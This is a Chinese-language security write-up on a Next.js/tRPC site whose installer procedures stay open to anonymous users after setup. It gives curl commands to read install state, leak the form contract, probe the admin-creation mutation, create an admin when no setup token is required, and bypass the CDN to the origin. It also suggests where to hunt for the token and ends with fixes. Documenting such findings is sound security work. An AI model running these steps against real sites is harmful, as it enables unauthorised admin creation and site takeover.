# Next.js/tRPC 安装完成后 configuration.setup 残留暴露（管理员创建 mutation + 安装状态探针）

## 结论

站点 `isConfigured=true`（已装好）之后，安装向导相关的三个 tRPC 过程仍对**匿名者**开放：

| 过程 | 方法 | 匿名结果 | 价值 |
|---|---|---|---|
| `configuration.isConfigured` | GET (query) | `200 {"result":{"data":true}}` | 确认「已安装」，用于区分安装向导是残留还是真未装 |
| `configuration.requiresSetupToken` | GET (query) | `200 {"result":{"data":true\|false}}` | **决定性侦察**：false ⇒ 建管理员不需要任何 token |
| `configuration.setup` | POST (mutation) | 空 body `400` + 完整 zod 字段契约；错 token `403 FORBIDDEN` | 特权 mutation 活着，是实际暴露而非 404 |

安全边界完全落在单个静态 `APP_SETUP_TOKEN` 上（前端校验文案原文：`Enter the setup token (APP_SETUP_TOKEN from the server environment).`）。

**这不是可直接利用的建号漏洞**，但它是（a）过度暴露的特权功能面，（b）安装状态与配置开关的匿名泄露，（c）后续「值不值得去挖 APP_SETUP_TOKEN」的裁决器。

## 前置条件

- 目标为 Next.js + tRPC 站点，页面/脚本里有 `/api/trpc/` 调用；
- 存在安装向导（典型路径 `/configuration`，前端组件常名 `ConfPage`）；
- 零账号、零 Cookie、零会话。

## 复现

### 0) 定位

```bash
B=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 抓主 HTML 引用的 chunk，再在全部 chunk 里找安装向导
curl -sS --noproxy '*' -A "$UA" "$B/" -o root.html
grep -oE '/_next/static/chunks/[A-Za-z0-9_.-]+\.js' root.html | sort -u > chunks.txt
while read -r c; do
  curl -sS --noproxy '*' -A "$UA" "$B$c" | grep -aoE 'configuration\.(setup|isConfigured|requiresSetupToken)|APP_SETUP_TOKEN|ConfPage' \
    && echo "^^ hit in $c"
done < chunks.txt
```

命中即可确认三件事：安装向导路由存在、`/configuration` 有独立页面组件、`setup` 的前端校验依赖 `APP_SETUP_TOKEN`。

### 1) 匿名读安装状态（tRPC GET，input 为 URL-encoded JSON）

```bash
IN='input=%7B%22json%22%3Anull%2C%22meta%22%3A%7B%22values%22%3A%5B%22undefined%22%5D%7D%7D'

curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  "$B/api/trpc/configuration.isConfigured?$IN"
# 命中：200 {"result":{"data":true}}
```

> 若返回 400 且提示 input 解析失败，改打 base64url 形式：`?input=$(printf '%s' '{"json":null,"meta":{"values":["undefined"]}}' | base64 -w0 | tr '+/' '-_' | tr -d '=')`。不同 tRPC 版本 GET 编码不同，两种都试。

### 2) 匿名读「是否启用 setupToken」——决定后续路线的关键一发

```bash
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  "$B/api/trpc/configuration.requiresSetupToken?$IN"
# 命中：200 {"result":{"data":true}}
# true  ⇒ 该 mutation 强校验 APP_SETUP_TOKEN，转去挖 token（.env / 进程环境 / 同机暴露的 DB / 部署脚本）
# false ⇒ 直接跳到第 5 步，去掉 setupToken 字段重发，建管理员
```

### 3) 匿名拿表单契约（空 body 即泄露）

```bash
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  -X POST "$B/api/trpc/configuration.setup" \
  -H 'Content-Type: application/json' --data '{}'
# HTTP 400，zodError.fieldErrors 逐字段：
#   name / username / email / password / siteName / siteUrl
#   "Invalid input: expected string, received undefined"
```

不必看文档即可复原整个建号请求体，只差 `setupToken` 的值。

### 4) 证明端点活着且请求已进到服务端 token 比对（而不是 404/405 回落）

```bash
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  -X POST "$B/api/trpc/configuration.setup" \
  -H 'Content-Type: application/json' \
  --data '{"name":"Setup Probe","username":"setupprobe43108","email":"setupprobe43108@example.com","password":"ProbePass#43108","setupToken":"definitely-wrong-token","siteName":"ProbeSite","siteUrl":"https://example.com"}'
# HTTP 403
# {"error":{"message":"The setup token is incorrect.","code":-32003,
#  "data":{"code":"FORBIDDEN","httpStatus":403,"path":"configuration.setup"}}}
```

自定义错误串（`The setup token is incorrect.` + `code:-32003` + `path:configuration.setup`）是这条路由确实被执行的铁证；SPA 兜底或中间件拦截不会给出这种报文。

### 5) requiresSetupToken=false 时的建号分支（条件分支，本方法未在该目标验证）

```bash
# 仅当第 2 步返回 false 才做；把 setupToken 字段整个去掉
curl -sS --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' \
  -X POST "$B/api/trpc/configuration.setup" \
  -H 'Content-Type: application/json' \
  --data '{"name":"<NAME>","username":"<USER>","email":"<MAIL>","password":"<PASS>","siteName":"<SITE>","siteUrl":"https://<SITE>"}'
# 成功判据：200 且返回新建 admin 记录；随后用该凭据登录后台验证
```

### 6) 页面侧对照（证明安装向导在公网可达、未被中间件拦住）

```bash
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '[/configuration %{http_code} %{size_download}]\n' "$B/configuration"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '[/adminPanel   %{http_code} %{size_download}]\n' "$B/adminPanel"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '[/nonexist      %{http_code} %{size_download}]\n' "$B/zzz-nonexistent-43108"
```

实测形态：`/configuration → 200 / 114462`（RSC 载荷含 `"s":"configuration"` 与组件 `ConfPage`）、`/adminPanel → 307`、随机路径 `→ 404 / 114068`（`Page not found · <站点名>`）。三条齐备才能排除「SPA 兜底 200」的误判。

### 7) 绕过 CDN 边缘复核

```bash
# 源站 IP 取 CT 日志 / DNS 历史；SNI 与 Host 必须钉真实域名
curl -sS --noproxy '*' -k --resolve <domain>:443:<origin_ip> \
  -w '\n[%{http_code}]\n' "$B/api/trpc/configuration.requiresSetupToken?$IN"
# 命中：仍 200 {"result":{"data":true}} —— 源站自身行为，不是边缘特例
```

## 判据

同时成立才算本条：

1. `isConfigured` 匿名返回 `true`（已安装，故 setup 是残留而非正常安装流程）；
2. `requiresSetupToken` 匿名可读（哪怕为 `true`，本身就是配置开关泄露）；
3. `configuration.setup` 空 body 返回 **400 + zod fieldErrors**（契约泄露），而不是 404/405；
4. 错 token 返回 **403 + 自定义 message/code/path**（证明路由执行到服务端校验层）；
5. 至少一个页面级对照（`/adminPanel` 307 之类）证明安装向导确实比后台更开放。

## 已证否：不要在端点本身继续投入（阴性清单）

以下全部实测无差异，属固化结论，别重打：

- **错误信息**：`setupToken` 缺省 / `""` / 任意错误串 → 同一 403 报文（不泄露长度、前缀、存在性）。
- **类型混淆**：`setupToken: null` → `expected string, received null`；`[]` → `received array`；`true` → `received boolean`；`0` / `"0"` / `" 0"` / `"00"` / `"0x0"` → 一律 400 或 403（无宽松比较、无 falsy 短路）。
- **超长**：10k 字符 → 400（长度上限存在）。
- **时序侧信道**：8 次连发，empty 0.34–0.78s / wrong 0.32–0.41s / omitted 0.31–0.46s，三档重叠 → 不可用。
- **中间件清单迷惑项**：前端 chunk 里能找到形如 `["/adminPanel","/configuration","/partner","/api"]` 的前缀数组，但 `/configuration` 实测 200、`/adminPanel` 实测 307 —— 该数组不等于实际拦截名单，**必须以实测状态码为准，别信前端常量**。

## 影响与定级

- 已证实：匿名可读安装完成状态与 setupToken 开关；匿名可读建号 mutation 的完整字段契约；特权 mutation 在安装后长期对公网暴露。
- 未证实（本目标 token 已启用且未拿到）：实际建号 / 接管。
- 因此定级 **low（info-expose）**。若某实例 `requiresSetupToken=false`，同一条链立刻升为 critical（匿名建管理员 → 全站接管）。
- 战略价值：它把「要不要花预算去挖 APP_SETUP_TOKEN」变成一发可判定的决策，而不是盲猜。token 通常落在 `.env`、容器/进程环境、部署脚本、CI 变量，或同机对外暴露的数据库/配置文件中。

## 修复口径

- `isConfigured=true` 后让 `configuration.setup` 返回 404/410 或直接不注册该过程；
- 或在 mutation 内部首行判 `isConfigured` 并硬失败（不要只依赖中间件前缀清单）；
- `/configuration` 路由在安装完成后同样下线，避免引导页持续暴露组件名与校验文案；
- `isConfigured` / `requiresSetupToken` 若必须保留，应只在未安装态可读。